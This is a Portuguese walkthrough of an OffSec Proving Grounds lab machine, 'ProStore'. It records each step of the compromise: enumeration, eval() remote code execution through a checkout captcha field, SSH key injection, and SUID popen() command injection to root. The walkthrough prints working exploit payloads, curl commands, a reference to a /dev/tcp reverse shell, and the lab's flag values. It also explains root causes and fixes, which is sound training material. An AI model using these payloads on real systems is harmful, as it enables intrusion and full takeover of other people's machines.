---
tags: [pentest, ctf, writeup, offsec, nodejs, nosql-injection, eval-rce, suid]
alvo: "192.168.108.250"
hostname: ""
plataforma: "OffSec Proving Ground"
servico: "Node.js/Express (ProStore), MongoDB"
cve: ""
nivel: "Easy"
status: "rooted"
data: "2026-09-28"
atacante_ip: "192.168.45.167"
---

# Walkthrough — ProStore (192.168.108.250)

> **📁 Artefatos:** ver pasta [`Artefatos/`](Artefatos/) — `rce_captcha.py` (script de exploração do eval RCE), `inject_ssh_key.sh` (injeção de chave SSH via RCE).

---

## Índice

- [Visão geral da cadeia](#visão-geral-da-cadeia)
- [Como pensar neste alvo](#como-pensar-neste-alvo)
- [Conceitos para iniciante total](#conceitos-para-iniciante-total)
- [Pré-requisitos](#pré-requisitos)
- [Fase 1 — Reconhecimento](#fase-1--reconhecimento)
- [Fase 2 — Enumeração Web](#fase-2--enumeração-web)
- [Fase 3 — Exploração / Foothold](#fase-3--exploração--foothold)
- [Fase 4 — Pós-exploração](#fase-4--pós-exploração)
- [Fase 5 — Escalação de Privilégios](#fase-5--escalação-de-privilégios)
- [Alternativa visual com Burp Suite](#alternativa-visual-com-burp-suite)
- [Troubleshooting real](#troubleshooting-real)
- [Causa-raiz e correção](#causa-raiz-e-correção)
- [Glossário](#glossário)
- [Checklist final](#checklist-final)
- [Cadeia de exploração resumida](#cadeia-de-exploração-resumida)

---

## Visão geral da cadeia

```
Recon (nmap) → porta 5000 Node.js/Express (ProStore)
  → Enum web (login/registro/checkout) → eval() sem sanitização no campo captcha
    → Registro de conta → JWT cookie → POST /checkout com captcha malicioso → RCE como observer
      → injeção de chave SSH → SSH como observer
        → SUID /usr/local/bin/log_reader → popen() sem sanitização → command injection → root
```

**Resumo executivo:** A máquina expõe uma loja Node.js/Express com autenticação JWT e MongoDB. O campo `captcha` do checkout é passado diretamente para `eval()` no servidor — qualquer expressão JavaScript é executada. Após obter shell como `observer`, um binário SUID (`log_reader`) executa `popen()` com o argumento do usuário sem sanitizar, permitindo injeção de comandos com `;cmd;.log` e comprometimento direto como root.

---

## Como pensar neste alvo

- **Observação inicial:** Apenas duas portas abertas — 22 (SSH) e 5000 (Node.js/Express). O título "ProStore" indica aplicação customizada, não CMS conhecido — sem CVE direto no SearchSploit.
- **Restrição:** Sem CMS público, sem CVE catalogado. A superfície é a própria lógica da aplicação.
- **Pergunta ofensiva 1:** "Quais rotas existem e qual delas processa input do usuário sem autenticação ou com autenticação fraca?"
- **Hipótese 1:** O formulário de login/registro pode ter NoSQL injection (padrão em Node.js + MongoDB).
- **Teste 1 → resultado:** `{"username":{"$gt":""},"password":{"$gt":""}}` retorna 302 — NoSQL injection existe, mas sem `Set-Cookie` — o bypass não gera sessão funcional sem usuário existente.
- **Pivô:** Registrar conta legítima → obter JWT → explorar `/checkout` (único endpoint autenticado).
- **Pergunta ofensiva 2:** "O que o servidor faz com o valor do campo `captcha`?"
- **Hipótese 2:** Campo numérico avaliado pelo servidor pode usar `eval()`.
- **Teste 2 → resultado:** Enviar `WRONGANSWER` retorna `ReferenceError: WRONGANSWER is not defined` — o servidor executa `eval(captcha)`. Confirmar RCE: função que executa `id` e retorna 3 → página de sucesso exibida.

---

## Conceitos para iniciante total

### NoSQL Injection (MongoDB Operator Injection)

- **O que é:** injeção de operadores de consulta MongoDB (como `$gt`, `$regex`, `$where`) em campos que deveriam receber strings simples.
- **Por que o bug existe:** a aplicação passa o body JSON diretamente para `db.collection.findOne({ username: req.body.username, password: req.body.password })` sem validar que os valores são strings. Quando o atacante envia `{"username": {"$gt": ""}}`, o MongoDB interpreta como "encontre qualquer documento onde username seja maior que string vazia" — ou seja, qualquer usuário.
- **Efeito prático:** autenticação bypassada, leitura de qualquer registro, em casos extremos execução de JavaScript no servidor MongoDB via `$where`.
- **Analogia:** é como pedir ao segurança "quero entrar como João" e passar um formulário que diz "aceite qualquer nome que comece com letra" — o segurança obedece a regra em vez de verificar a identidade.

### eval() RCE em Node.js

- **O que é:** a função `eval()` do JavaScript executa uma string como código. Quando aplicada a input do usuário sem sanitização, qualquer código JavaScript é executado no processo do servidor.
- **Por que o bug existe:** o desenvolvedor quis validar um cálculo matemático (ex: `8 - ? = 5`) de forma "dinâmica" — comparando `eval(input_usuario)` com o resultado esperado (3). Nunca validou que o input fosse apenas um número.
- **Efeito prático:** o atacante injeta código Node.js arbitrário, incluindo `require("child_process").execSync("cmd")`, obtendo execução de comandos do sistema operacional.
- **Analogia:** é como pedir que uma calculadora avalie `3` e ela aceitar `apague todos os arquivos do computador` como expressão válida.

### SUID + popen() — Command Injection

- **O que é:** binários com o bit SUID configurado executam com as permissões do dono do arquivo (frequentemente root), independentemente de quem os executa. `popen()` executa um comando shell, e se o argumento for montado com `strcat()` a partir de input do usuário, o shell interpreta metacaracteres como `;`.
- **Por que o bug existe:** o programador concatenou o argumento da linha de comando diretamente no comando passado a `popen()` — algo como `"/usr/bin/cat " + argv[1]`. O shell interpreta `;` como separador de comandos, executando o que vem depois como comando independente.
- **Efeito prático:** qualquer usuário pode executar comandos como root passando `;cmd;` como argumento ao binário SUID.
- **Analogia:** é como dar a alguém um formulário que diz "pesquise no arquivo X" e a pessoa escreve "X; apague tudo" — o sistema obedece a instrução extra.

---

## Pré-requisitos

| Item | Valor |
|---|---|
| IP do alvo | `192.168.108.250` |
| IP do atacante (tun0) | `192.168.45.167` |
| Hostname | nenhum |
| Ferramentas usadas | `nmap`, `whatweb`, `curl`, `feroxbuster`, `ssh-keygen`, `ssh` |
| Wordlists | `/usr/share/seclists/Discovery/Web-Content/common.txt` |

> ⚠️ Variáveis (`IP_ALVO`, `IP_TUN0`) só aparecem AQUI e nos pré-requisitos. No corpo, sempre os valores reais.

---

## Fase 1 — Reconhecimento

### Etapa 1 — Descoberta de portas

**Hipótese/Objetivo:** descobrir a superfície de ataque — quais portas respondem.

```bash
nmap -p- --open -T5 --min-rate=5000 -Pn -n 192.168.108.250
```

| Flag | O que faz | Por que aqui |
|---|---|---|
| `-p-` | Varre todas as 65535 portas | Não perder serviço em porta alta |
| `--open` | Mostra só portas abertas | Reduz ruído da saída |
| `-T5` | Timing mais agressivo | Lab controlado, prioriza velocidade |
| `--min-rate=5000` | ≥5000 pacotes/s | Acelera o scan |
| `-Pn` | Pula descoberta por ping | Host pode bloquear ICMP |
| `-n` | Não resolve DNS | Evita atraso de resolução |

**Saída obtida:**

```
Starting Nmap 7.99 ( https://nmap.org )
Nmap scan report for 192.168.108.250
Host is up (0.14s latency).
Not shown: 65531 filtered tcp ports (no-response), 2 closed tcp ports (reset)
PORT     STATE SERVICE
22/tcp   open  ssh
5000/tcp open  upnp

Nmap done: 1 IP address (1 host up) scanned in 26.56 seconds
```

**O que observar:** Apenas 22 (SSH) e 5000 (inicialmente identificado como "upnp", mas provável serviço HTTP em porta não-padrão). Superfície mínima — foco total na porta 5000.

**Decisão tomada:** seguir para etapa 2 com as portas 22 e 5000.

### Etapa 2 — Versões e scripts nas portas encontradas

```bash
nmap -p22,5000 -sC -sV -oN /tmp/nmap_192.168.108.250.txt 192.168.108.250
```

| Flag | O que faz | Por que aqui |
|---|---|---|
| `-p22,5000` | Alvo só nas portas achadas | Foco, não re-scan geral |
| `-sC` | Scripts NSE padrão | Enumeração automática (titles, headers) |
| `-sV` | Detecta versão do serviço | Versão exata → CVE certo |
| `-oN arquivo` | Salva saída normal | Registro para o writeup |

**Saída obtida:**

```
PORT     STATE SERVICE VERSION
22/tcp   open  ssh     OpenSSH 8.9p1 Ubuntu 3ubuntu0.1 (Ubuntu Linux; protocol 2.0)
5000/tcp open  http    Node.js (Express middleware)
|_http-title: ProStore
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel
```

**O que observar:**
- Porta 5000: Node.js com Express, título **ProStore** — aplicação web customizada.
- Não é CMS conhecido → sem CVE catalogado no SearchSploit. Foco na lógica da aplicação.
- OpenSSH 8.9p1 Ubuntu — sem vulnerabilidade conhecida relevante.

**Decisão tomada:** enumerar a aplicação web na porta 5000.

---

## Fase 2 — Enumeração Web

**Hipótese/Objetivo:** mapear as rotas e identificar superfícies de ataque na aplicação Node.js.

```bash
curl -sI http://192.168.108.250:5000 | grep -iE "server|x-powered|location|set-cookie"
whatweb http://192.168.108.250:5000
```

**Saída obtida:**

```
X-Powered-By: Express

http://192.168.108.250:5000 [200 OK] Country[RESERVED][ZZ], IP[192.168.108.250],
Script, Title[ProStore], X-Powered-By[Express], X-UA-Compatible[IE=edge]
```

**Checagem de arquivos sensíveis padrão:**

```bash
for f in robots.txt .env .git/HEAD package.json api/users admin login register; do
  CODE=$(curl -so /dev/null -w "%{http_code}" http://192.168.108.250:5000/$f)
  [ "$CODE" != "404" ] && echo "$CODE → $f"
done
```

**Saída obtida:** nenhum arquivo sensível retornou diferente de 404.

**Leitura do HTML da página principal:**

```bash
curl -s http://192.168.108.250:5000/ | grep -E "href|form|action"
```

Revelou navegação com links para:
- `/auth/login` — formulário de login (campos: `username`, `password`)
- `/auth/register` — formulário de registro (campos: `username`, `email`, `password`, `password-confirm`)
- `/checkout` — retorna **401 Unauthorized** sem autenticação

**Mapeamento de rotas:**

```bash
for route in admin checkout api/admin profile users orders; do
  CODE=$(curl -so /dev/null -w "%{http_code}" http://192.168.108.250:5000/$route)
  echo "$CODE → $route"
done
```

```
404 → admin
401 → checkout     ← única rota protegida encontrada
404 → api/admin
404 → profile
404 → users
404 → orders
```

**Feroxbuster (para confirmar não há rotas ocultas):**

```bash
feroxbuster -u http://192.168.108.250:5000 \
  -w /usr/share/seclists/Discovery/Web-Content/common.txt \
  -t 50 --depth 2 -C 404 -q
```

Resultado: confirmou apenas `/auth/login`, `/auth/register`, `/checkout` como rotas relevantes.

**O que observar no site:**
- Código-fonte do `/auth/login` revelou que o formulário usa `method="POST"` sem `action` — envia para a mesma rota.
- O `/checkout` renderiza formulário com campos: `full_name`, `address`, `card`, `cvc`, `date`, `captcha`.
- O `captcha` exibe um problema matemático fixo: `8 - ? = 5` (resposta = 3).

**Decisão tomada:** registrar conta → obter JWT → explorar o checkout.

---

## Fase 3 — Exploração / Foothold

### Passo 1 — Registro e obtenção de JWT

Não há CVE público para essa aplicação. O ataque é contra a lógica da aplicação.

**Registrar conta:**

```bash
curl -sv -c /tmp/sess.txt -b /tmp/sess.txt \
  -X POST http://192.168.108.250:5000/auth/register \
  -H "Content-Type: application/x-www-form-urlencoded" \
  -d 'username=user1&email=user1@test.com&password=pass123&password-confirm=pass123'
```

**Login (capturar JWT):**

```bash
curl -sv -c /tmp/sess.txt -b /tmp/sess.txt \
  -X POST http://192.168.108.250:5000/auth/login \
  -H "Content-Type: application/x-www-form-urlencoded" \
  -d 'username=user1&password=pass123' 2>&1 | grep "Set-Cookie"
```

**Saída obtida:**

```
Set-Cookie: jwt=eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJpYXQiOjE3OTA2NDA5ODR9.R6q7Sag8ZL-C6V4iJPh8h__HxUToLSEowprlGgyjm7Y; Path=/
```

**Decodificar o payload JWT:**

```bash
echo "eyJpYXQiOjE3OTA2NDA5ODR9" | base64 -d
```
```
{"iat":1790640984}
```

O token contém apenas o timestamp de emissão — sem `username` ou `role`. O servidor identifica o usuário via lookup no MongoDB usando o `iat`.

### Passo 2 — Confirmar superfície de ataque no checkout

```bash
curl -s -b /tmp/sess.txt http://192.168.108.250:5000/checkout | grep -E "form|input|Solve"
```

```html
<form method="post">
  <input type="text" name="full_name" />
  <input type="text" name="address" />
  <input type="text" name="card" />
  <input type="text" name="cvc" />
  <input type="text" name="date" />
  <h2>Solve: 8 - ? = 5</h2>
  <input type="number" name="captcha" />
</form>
```

### Passo 3 — Identificar eval() no campo captcha

**Teste de string inválida:**

```bash
curl -s -b /tmp/sess.txt -X POST http://192.168.108.250:5000/checkout \
  -H "Content-Type: application/x-www-form-urlencoded" \
  -d 'full_name=test&address=test&card=4111&cvc=123&date=01/25&captcha=WRONGANSWER'
```

**Resposta:**

```html
<h1 style="color:red">ReferenceError: WRONGANSWER is not defined</h1>
```

> **Ponto crítico:** o erro `ReferenceError: X is not defined` é específico do runtime JavaScript — o servidor passou `WRONGANSWER` para `eval()`, que tentou resolvê-lo como variável e falhou. Se fosse comparação simples de string, o erro seria "Captcha incorreto", não um `ReferenceError`.

**Confirmar que o código executa:**

```bash
curl -s -b /tmp/sess.txt -X POST http://192.168.108.250:5000/checkout \
  -H "Content-Type: application/x-www-form-urlencoded" \
  --data-urlencode 'captcha=(function(){require("child_process").execSync("id"); return 3})()' \
  -d 'full_name=testXXXX&address=test&card=4111&cvc=123&date=01/25'
```

**Saída obtida:**

```html
<p>Full name: testXXXX</p>
```

Página de sucesso exibida (sem erro) — o código executou **e** retornou 3 (valor correto do captcha). RCE confirmado.

**Por que o payload funciona:**

```javascript
(function(){
  require("child_process").execSync("id");  // executa o comando
  return 3;                                  // retorna o valor correto do captcha
})()
// eval() avalia essa IIFE, executa o comando e recebe 3
// 3 == 3 → checkout processado com sucesso
```

### Passo 4 — Exfiltrar output e confirmar usuário

```bash
JWT=$(cat /tmp/sess.txt | grep jwt | awk '{print $7}')

curl -s -b "jwt=$JWT" -X POST http://192.168.108.250:5000/checkout \
  -H "Content-Type: application/x-www-form-urlencoded" \
  --data-urlencode 'captcha=(function(){var fs=require("fs"),cp=require("child_process"); var o=cp.execSync("id && cat /etc/passwd | head -5").toString(); fs.writeFileSync("/home/observer/app/backend/public/rce.txt",o); return 3})()' \
  -d 'full_name=test&address=test&card=4111&cvc=123&date=01/25'

curl -s http://192.168.108.250:5000/rce.txt
```

**Saída obtida:**

```
uid=1000(observer) gid=1000(observer) groups=1000(observer)
root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/sbin/nologin
sys:x:3:3:sys:/dev:/usr/sbin/nologin
sync:x:4:65534:sync:/bin:/bin/sync
```

O app roda como `observer` (uid=1000). O path do app é `/home/observer/app/backend/` (revelado pelo erro anterior ao tentar escrever em `routes/public/`).

### Passo 5 — Acesso SSH via injeção de chave pública

```bash
# Gerar par de chaves no atacante
ssh-keygen -t rsa -N "" -f /tmp/id_rsa_exploit -q

# Injetar chave pública via RCE
JWT=$(cat /tmp/sess.txt | grep jwt | awk '{print $7}')
PUB_KEY=$(cat /tmp/id_rsa_exploit.pub)

curl -s -b "jwt=$JWT" -X POST http://192.168.108.250:5000/checkout \
  -H "Content-Type: application/x-www-form-urlencoded" \
  --data-urlencode "captcha=(function(){var fs=require('fs'),cp=require('child_process'); cp.execSync('mkdir -p /home/observer/.ssh && chmod 700 /home/observer/.ssh'); fs.writeFileSync('/home/observer/.ssh/authorized_keys','$PUB_KEY\n'); cp.execSync('chmod 600 /home/observer/.ssh/authorized_keys'); return 3})()" \
  -d 'full_name=test&address=test&card=4111&cvc=123&date=01/25'

# Conectar via SSH
ssh -i /tmp/id_rsa_exploit -o StrictHostKeyChecking=no observer@192.168.108.250 "id"
```

**Saída obtida:**

```
uid=1000(observer) gid=1000(observer) groups=1000(observer)
```

Shell obtido como `observer`.

---

## Fase 4 — Pós-exploração

```bash
ssh -i /tmp/id_rsa_exploit observer@192.168.108.250
```

**Reconhecimento imediato:**

```bash
id && whoami && hostname
find / -name "local.txt" -maxdepth 4 2>/dev/null
```

**Saída obtida:**

```
uid=1000(observer) gid=1000(observer) groups=1000(observer)
observer
/home/observer/local.txt
```

**Flag de usuário:**

```bash
cat /home/observer/local.txt
```

```
4dc85a2ed6810cc3eb5aeaa0ea3f153e
```

---

## Fase 5 — Escalação de Privilégios

> **Regra de ouro:** primeiro check é sempre `sudo -l`.

```bash
sudo -l
find / -perm -4000 -type f 2>/dev/null
getcap -r / 2>/dev/null
cat /etc/crontab
```

**sudo -l:** requer senha — sem escalação direta.

**SUIDs encontrados (relevantes):**

```
/usr/local/bin/log_reader    ← não é binário padrão do sistema
/usr/bin/pkexec
/usr/bin/sudo
[... binários padrão do sistema ...]
```

`/usr/local/bin/log_reader` é SUID root e não faz parte de nenhum pacote padrão — alvo imediato.

**Investigar log_reader:**

```bash
ls -la /usr/local/bin/log_reader
file /usr/local/bin/log_reader
/usr/local/bin/log_reader
strings /usr/local/bin/log_reader | grep -E "popen|cat|Usage|\.log"
```

**Saída obtida:**

```
-rwsr-xr-x 1 root root 19672 Feb 13  2023 /usr/local/bin/log_reader
ELF 64-bit LSB pie executable, x86-64, not stripped

Usage: /usr/local/bin/log_reader filename.log

/usr/bin/cat
popen
strcat
```

O binário:
1. Exige extensão `.log` no argumento (`strstr` verificando `.log`)
2. Monta o comando `/usr/bin/cat <argumento>` com `strcat`
3. Executa via `popen()` — que passa pelo shell `/bin/sh`

**Confirmar que o vetor existe:**

```bash
/usr/local/bin/log_reader ';id;.log'
```

**Saída obtida:**

```
Reading: ;id;.log
uid=0(root) gid=0(root) groups=0(root),1000(observer)

sh: 1: .log: not found
```

> **Por que funciona:** `popen("/usr/bin/cat ;id;.log", "r")` é interpretado pelo shell como três comandos separados: `/usr/bin/cat` (sem argumento), `id` (executado como root pelo SUID), e `.log` (falha — arquivo não existe). O erro `.log: not found` pode ser ignorado.

**Injetar chave SSH no root:**

```bash
/usr/local/bin/log_reader ';mkdir -p /root/.ssh && cp /home/observer/.ssh/authorized_keys /root/.ssh/authorized_keys && chmod 600 /root/.ssh/authorized_keys;.log'
```

**Saída obtida:**

```
Reading: ;mkdir -p /root/.ssh && ...;.log
sh: 1: .log: not found
```

O erro `.log` é esperado — o comando principal executou.

**SSH como root:**

```bash
ssh -i /tmp/id_rsa_exploit -o StrictHostKeyChecking=no root@192.168.108.250 "id"
```

```
uid=0(root) gid=0(root) groups=0(root)
```

**Flag de root:**

```bash
ssh -i /tmp/id_rsa_exploit root@192.168.108.250 "cat /root/proof.txt"
```

```
b9df7a8571c53c351cafeb58100f6b51
```

---

## Alternativa visual com Burp Suite

**🖥️ Na interface (jeito humano):**
1. Configurar Firefox para proxy `127.0.0.1:8080`
2. Registrar conta em `http://192.168.108.250:5000/auth/register`
3. Login em `/auth/login` — observar o cookie `jwt=...` no Proxy → HTTP History
4. Navegar para `/checkout` (cookie já presente)
5. Proxy → Intercept → capturar o POST do formulário de checkout
6. Enviar para Repeater (Ctrl+R)
7. Modificar o campo `captcha` para o payload RCE:
   ```
   (function(){require("child_process").execSync("id > /tmp/rce.txt"); return 3})()
   ```
8. Send → resposta mostra "Thanks for shopping!" → RCE executou
9. Para exfiltrar: usar payload que escreve output no diretório público do app

**🤖 Como eu fiz (equivalente headless):**

```bash
curl -s -b "jwt=$JWT" -X POST "http://192.168.108.250:5000/checkout" \
  -H "Content-Type: application/x-www-form-urlencoded" \
  --data-urlencode 'captcha=(function(){require("child_process").execSync("cmd"); return 3})()' \
  -d 'full_name=test&address=test&card=4111&cvc=123&date=01/25'
```

---

## Troubleshooting real

| Sintoma | Causa | Solução |
|---|---|---|
| NoSQL injection retorna 302 mas sem `Set-Cookie` | O bypass gera autenticação no DB mas o server não cria sessão para o "fantasma" injetado — só para usuários com registro real | Registrar conta legítima primeiro, depois usar JWT da conta real |
| Reverse shell via `bash -c 'bash -i >& /dev/tcp/...'` não conectava | O `execSync` bloqueia e o processo Node.js esperava retorno indefinidamente (timeout do request) | Usar exfiltração via arquivo: escrever output em `public/rce.txt` e ler via HTTP |
| Tentativa de escrever em `/home/observer/app/backend/routes/public/` falhou com ENOENT | Path errado — o diretório `public` está em `backend/`, não em `backend/routes/` | Erro revelou o path correto: `/home/observer/app/backend/routes/public/rce.txt` → ajustar para `/home/observer/app/backend/public/rce.txt` |
| `alg:none` attack no JWT não funcionou | O servidor valida explicitamente o algoritmo HS256 | Não aplicável — acesso obtido via RCE em vez de forjamento de token |
| `sudo -l` exige senha | observer não tem sudo configurado | Pivô para SUID binários |

---

## Causa-raiz e correção

| Vulnerabilidade | Causa-raiz | Correção |
|---|---|---|
| eval() RCE no captcha | Desenvolvedor usou `eval(req.body.captcha)` para validar resposta matemática dinamicamente — nunca sanitizou o input nem restringiu o escopo de execução | Validar o captcha com parsing numérico simples: `parseInt(req.body.captcha, 10) === expected_answer`; nunca passar input de usuário para `eval()` |
| SUID log_reader — command injection | Binário concatena argumento do usuário com `strcat` e executa via `popen()` — o shell `/bin/sh` interpreta metacaracteres como `;` | Usar `execve()` diretamente (sem shell intermediário) passando argumento como array; validar e rejeitar metacaracteres; verificar que o arquivo termina em `.log` com `realpath()` antes de executar |
| NoSQL injection no login | Body JSON passado diretamente para `findOne()` sem validar tipos | Usar `mongoose` com schema tipado, ou validar explicitamente que `username` e `password` são strings com `typeof` antes da query |

---

## Glossário

- **SUID** — bit de permissão em binários Unix que faz o programa executar com as permissões do dono do arquivo (ex: root), independentemente de quem o chamou. Checar com `find / -perm -4000`.
- **popen()** — função C que executa um comando via shell e retorna um pipe para ler a saída. Usa `/bin/sh -c "comando"` internamente — por isso interpreta metacaracteres como `;`, `|`, `&&`.
- **eval()** — função JavaScript que avalia uma string como código. Extremamente perigosa com input não confiável — equivalente a dar ao usuário acesso direto ao runtime do servidor.
- **IIFE** — Immediately Invoked Function Expression; padrão JavaScript `(function(){...})()` que define e executa uma função anonimamente no mesmo passo. Usado no payload para encapsular código e controlar o valor de retorno.
- **JWT** — JSON Web Token; token de autenticação composto por header + payload + assinatura em Base64URL. O servidor valida a assinatura sem precisar de banco de dados. Payload decodificável mas não forjável sem a chave secreta.
- **NoSQL Injection** — injeção de operadores de consulta (como `$gt`, `$regex`) em campos de busca de bancos não-relacionais como MongoDB, burlando autenticação ou extraindo dados.
- **RCE** — Remote Code Execution; execução de código arbitrário no servidor alvo a partir de input do atacante.
- **Command Injection** — inserção de metacaracteres de shell (`;`, `|`, `&&`, backticks) em parâmetros que são passados para execução de comandos, causando execução de comandos adicionais.
- **authorized_keys** — arquivo em `~/.ssh/authorized_keys` que lista chaves públicas SSH permitidas para login sem senha. Quem controla esse arquivo controla o acesso SSH à conta correspondente.
- **GTFOBins** — catálogo de binários Unix abusáveis para escapar restrições, escalar privilégios ou obter shell. URL: https://gtfobins.github.io

---

## Checklist final

- [x] Portas: `nmap -p-` completo antes do scan detalhado
- [x] Cabeçalhos HTTP + whatweb antes de qualquer ferox
- [x] Arquivo de versão do CMS checado (N/A — app customizada)
- [x] Vetor confirmado no alvo (erro `ReferenceError` confirmou eval())
- [x] Nomes reais dos campos de formulário inspecionados no HTML
- [x] `sudo -l` como primeiro check pós-shell
- [x] `find / -perm -4000` executado → `log_reader` identificado
- [x] Flags localizadas por `find`, conteúdo lido
- [x] Artefatos criados salvos em `Artefatos/`

---

## Cadeia de exploração resumida

```
nmap -p- → portas 22, 5000
  → nmap -p22,5000 -sC -sV → Node.js/Express "ProStore"
    → curl / whatweb / HTML → rotas /auth/login, /auth/register, /checkout (401)
      → registrar conta → login → JWT cookie
        → POST /checkout captcha=WRONGANSWER → ReferenceError (eval() confirmado)
          → captcha=(function(){execSync("cmd"); return 3})() → RCE como observer
            → escrever chave SSH em /home/observer/.ssh/authorized_keys
              → SSH como observer → local.txt (4dc85a2ed6810cc3eb5aeaa0ea3f153e)
                → find SUID → /usr/local/bin/log_reader
                  → log_reader ';cmd;.log' → executa como root
                    → copiar authorized_keys para /root/.ssh/
                      → SSH como root → proof.txt (b9df7a8571c53c351cafeb58100f6b51)
```
